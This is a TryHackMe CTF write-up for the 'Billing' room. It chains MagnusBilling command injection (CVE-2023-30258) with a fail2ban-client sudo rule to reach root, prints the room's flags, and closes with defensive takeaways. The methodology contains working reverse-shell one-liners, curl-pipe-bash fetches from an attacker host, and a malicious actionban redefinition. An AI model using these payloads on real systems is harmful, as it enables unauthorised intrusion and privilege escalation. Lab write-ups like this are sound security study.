# Billing

![14 Billing](../assets/billing.jpg)

- **Room:** https://tryhackme.com/room/billing
- **Difficulty:** Medium
- **Type:** CTF — VM-based exploitation, no walkthrough
- **Official description:** "Some mistakes can be costly."

## Learning objectives

- Identify a VoIP billing stack from a port scan: MagnusBilling on Apache, backed by MariaDB, on top of the Asterisk PBX and its Call Manager interface
- Research a known vulnerability in third-party software (MagnusBilling v6/v7, CVE-2023-30258) and find the vulnerable endpoint
- Exploit unauthenticated command injection in a payment-gateway integration file (`icepay.php`) to get a reverse shell
- Enumerate privilege-escalation paths with `sudo -l` and understand how `fail2ban-client` can redefine a jail's action at runtime
- Turn a defensive service (fail2ban) into a root code-execution primitive by redefining a jail's `actionban` and triggering a ban on demand

## Tools used

`nmap` / `rustscan`, `feroxbuster`, `curl`, `netcat` (`nc`), `python3` (public MagnusBilling RCE PoC / Metasploit module for CVE-2023-30258 as an alternative foothold), `sudo`, `fail2ban-client`. A web server on the attacker machine (e.g. Python `http.server` or a simple file host) to serve the reverse-shell payload.

## Diagrams

### The attack chain — from payment plugin to root

```mermaid
flowchart LR
    A[Port scan\n22, 80, 3306, 5038] --> B[MagnusBilling\non Apache]
    B --> C[Command injection\nicepay.php?democ=]
    C --> D[Reverse shell\nas asterisk]
    D --> E[sudo -l\nfail2ban-client NOPASSWD]
    E --> F[Redefine sshd jail\nactionban]
    F --> G[banip 127.0.0.1\ntriggers action]
    G --> H[Root shell]
```

*Diagram: the whole room is two chained misconfigurations — an unsanitised payment-gateway parameter, then a sudo rule that hands a security tool's client to a service account. Diagram created for this writeup.*

### How fail2ban turns against itself

```mermaid
flowchart TD
    A[fail2ban daemon\nruns as root] --> B[Jails watch logs\nsshd, asterisk, mbilling_*]
    B --> C[Ban event fires]
    C --> D[actionban command runs\nas root]
    D --> E[Attacker redefines actionban\nvia sudo fail2ban-client set]
    E --> F[Attacker triggers ban\nfail2ban-client set sshd banip]
    F --> G[Payload executes as root]
```

*Diagram: jails decide *when* to act, actions decide *what* runs. Whoever can rewrite an action controls what runs as root. Diagram created for this writeup.*

## Methodology

### 1. Recon — a telecom stack, not a generic CMS

Start the lab machine and scan all ports:

```bash
nmap -sC -sV -p- <TARGET_IP>
```

```bash
rustscan -a <TARGET_IP> -r 1-65535 --ulimit 5000 -b 500 -t 2000 -- -Pn -sV -sC -T4
```

| Port | Service | Version |
|------|---------|---------|
| 22/tcp | SSH | OpenSSH 9.2p1 Debian |
| 80/tcp | HTTP | Apache 2.4.62 — MagnusBilling |
| 3306/tcp | MySQL | MariaDB 10.3.23 or earlier |
| 5038/tcp | Asterisk | Asterisk Call Manager 2.10.6 |

The theme is clear before the web page even loads: MagnusBilling, a VoIP billing platform, sitting on top of the Asterisk PBX it bills for, backed by MariaDB. Three unrelated-looking services that are actually one application.

Directory enumeration against the web root surfaces the stock MagnusBilling install structure — `lib/`, `fpdf/`, and a cluster of payment-gateway directories: `icepay/`, `mercadopago/`, `stripe/`, `anet/`, `PlacetoPay/`. Nothing custom has been bolted on, so the vulnerability is either a known CVE in this MagnusBilling version or a flaw in one of those payment integrations. Payment-gateway code is the right place to look first: it is maintained by whoever wrote the plugin, not the core team, and tends to be reviewed less.

### 2. Exploit research — a known command injection

Searching public CVEs for MagnusBilling v6 and v7 turns up unauthenticated command injection (CVE-2023-30258). The vulnerable spot is IcePay's integration file, `lib/icepay/icepay.php`, which accepts a `democ` parameter and passes it straight into a shell execution context — most likely building a command string for a payment verification or demo-mode check — instead of validating it. Anything after a shell metacharacter in that parameter rides along as a separate command.

Confirm the injection with a harmless time delay before going further:

```bash
curl "http://<TARGET_IP>/mbilling/lib/icepay/icepay.php?democ=/dev/null;sleep%2020"
```

A ~20-second response delay confirms commands are executing on the server.

### 3. Foothold — reverse shell as `asterisk`

Host a small reverse-shell script on the attacker machine and fetch it through the injection point. First, write the payload:

```bash
echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1' > shell.sh
```

Serve it (e.g. `python3 -m http.server 80` in the same directory) and start a listener:

```bash
nc -nvlp 4444
```

Then trigger the injection — the `/dev/null` up front is a plausible-looking value for `democ`, and the semicolon chains a `curl | bash` fetch-and-execute onto an otherwise unauthenticated request:

```bash
curl "http://<TARGET_IP>/mbilling/lib/icepay/icepay.php?democ=/dev/null;curl%20http://<ATTACKER_IP>/shell.sh%20|%20bash"
```

The listener catches the connection:

```bash
connect to [<ATTACKER_IP>] from (UNKNOWN) [<TARGET_IP>] 53710
asterisk@ip-10-49-178-53:/var/www/html/mbilling/lib/icepay$
```

Shell as `asterisk` — the system account the Asterisk/MagnusBilling services run under. No authentication, no exploit development, just an unsanitised parameter doing exactly what it was given.

> Note: one walkthrough describes the shell landing as `www-data`. The more detailed walkthroughs (including the captured terminal output above) show the shell as `asterisk`, which matches the service account MagnusBilling/Asterisk runs under — `asterisk` is used here.

An alternative foothold is the public Python PoC / Metasploit module for CVE-2023-30258, e.g.:

```bash
python3 magnus_rce.py -t http://<TARGET_IP>/ -lh <ATTACKER_IP> -lp 1337
```

### 4. User flag

With the shell, the user flag is one directory away:

```bash
cd /home/magnus
cat user.txt
# THM{4a6831d5f124b25eefb1e92e0f0da4ca}
```

**Answer — What is user.txt?: `THM{4a6831d5f124b25eefb1e92e0f0da4ca}`**

### 5. Privilege escalation — fail2ban hands over root

`sudo -l` is always the first thing to run after landing anywhere, and here it returns something worth pausing on:

```bash
sudo -l
```

```bash
User asterisk may run the following commands on ip-10-49-178-53:
    (ALL) NOPASSWD: /usr/bin/fail2ban-client
```

Fail2ban is a log-monitoring service that watches for malicious patterns — repeated failed SSH logins, for instance — and responds by banning the offending IP, typically by inserting a firewall rule. Its behaviour is split across two concepts: **jails**, which define what log files to watch and for which patterns, and **actions**, which define what actually runs when a ban fires. That `actionban` setting is the part that matters here — it is literally a shell command, configurable per jail.

The first instinct is to check whether the action config files under `/etc/fail2ban/action.d/*.conf` are writable, so a malicious command could just be edited in directly. They are not — root-owned, standard permissions, no path in through the filesystem. For a minute that makes the sudo rule look like a dead end.

The way through is in the `fail2ban-client` man page: you do not need to touch any file on disk — `fail2ban-client` can redefine a jail's action **live**, entirely from the command line. First, list the jails:

```bash
sudo /usr/bin/fail2ban-client status
```

```bash
Jail list: ast-cli-attck, ast-hgc-200, asterisk-iptables, asterisk-manager,
           ip-blacklist, mbilling_ddos, mbilling_login, sshd
```

Eight jails, including the standard `sshd` jail. Redefine its `actionban` to a reverse-shell payload (host `shell.sh` on the attacker machine and start a second listener, e.g. `nc -nvlp 4442`, first):

```bash
sudo /usr/bin/fail2ban-client set sshd action iptables-multiport actionban \
  "/bin/bash -c 'curl http://<ATTACKER_IP>:4443/shell.sh | bash'"
```

That command executes nothing by itself — it just rewrites what *will* run the next time the `sshd` jail decides to ban someone. To make that happen on demand rather than waiting for a real failed-login storm, tell fail2ban to ban an address yourself:

```bash
sudo /usr/bin/fail2ban-client set sshd banip 127.0.0.1
```

Banning loopback is enough to satisfy the ban condition, which fires the `actionban` command just set — as root, because fail2ban itself runs with root privileges to manage firewall rules. A tool whose entire purpose is blocking malicious activity just executed the payload with full system privileges.

> Tip: keep the payload-serving listener and the shell-catching listener separate. One `nc` session catching a raw `GET /shell.sh HTTP/1.1` request is just `curl` fetching the payload file as expected, not a failure.

The second listener catches the root connection:

```bash
connect to [<ATTACKER_IP>] from (UNKNOWN) [<TARGET_IP>] 34872
root@ip-10-49-178-53:/# cat /root/root.txt
THM{33ad5b530e71a172648f424ec23fae60}
```

**Answer — What is root.txt?: `THM{33ad5b530e71a172648f424ec23fae60}`**

### 6. The full chain

1. Unauthenticated command injection in `icepay.php`'s `democ` parameter → `curl | bash` payload → shell as `asterisk`
2. `sudo fail2ban-client` with NOPASSWD → redefined the `sshd` jail's `actionban` to a reverse-shell payload
3. `fail2ban-client set sshd banip 127.0.0.1` → triggered the ban → action ran as root → root shell

## All Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | What is user.txt? | `THM{4a6831d5f124b25eefb1e92e0f0da4ca}` |
| 2 | What is root.txt? | `THM{33ad5b530e71a172648f424ec23fae60}` |

Note on the flags: both values are identical across the two independent walkthroughs consulted (dev.to and motasem-notes.net), and the root flag also matches the video walkthrough's captured terminal output. The official room page itself only lists the two questions, so the flags were verified against walkthroughs rather than against the room text.

## Key takeaways

- Payment-gateway plugins are a classic weak spot: bolted onto the core application by separate teams and reviewed far less rigorously, they are where unauthenticated input handling bugs like this command injection live.
- Never pass unsanitised request parameters into a shell execution context. The `democ` parameter was one `;` away from full remote code execution — and bruteforcing was explicitly out of scope, because the intended path was research, not guessing.
- Granting sudo access to a tool's *client* binary is not the same as granting access to only its "safe" operations. `fail2ban-client`'s `set` subcommand can redefine the exact command that runs on a security event, turning a defensive daemon into an arbitrary root code-execution primitive.
- Before assuming a "monitoring" or "status" tool is safe to hand over via sudo, audit its full subcommand surface — the same question is worth asking of `systemctl`, `docker`, or any other client talking to a privileged daemon.
- Service accounts should carry the minimum sudo footprint required: question why a web-facing account needs any access to security tooling at all.

## Sources

- Official room: https://tryhackme.com/room/billing
